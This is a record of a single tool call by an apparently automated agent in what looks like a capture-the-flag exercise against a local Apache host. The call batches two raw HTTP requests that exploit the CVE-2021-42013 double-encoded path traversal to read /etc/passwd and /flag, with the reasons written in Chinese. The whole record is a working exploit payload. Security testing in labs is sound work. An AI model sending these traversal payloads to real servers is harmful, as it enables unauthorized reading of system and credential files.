# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"params":{"https":"no","packet":"GET /icons/.%%2e%%2e%%2f%%2e%%2e%%2f%%2e%%2e%%2fetc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32824\r\n\r\n","timeout":10},"reason":"CVE-2021-42013 双重编码穿越读取 /etc/passwd","tool_name":"do_http_request"},{"params":{"https":"no","packet":"GET /icons/.%%2e%%2e%%2f%%2e%%2e%%2f%%2e%%2e%%2fflag HTTP/1.1\r\nHost: 127.0.0.1:32824\r\n\r\n","timeout":10},"reason":"穿越读取根目录 /flag","tool_name":"do_http_request"}],"identifier":"traversal_batch"}
```

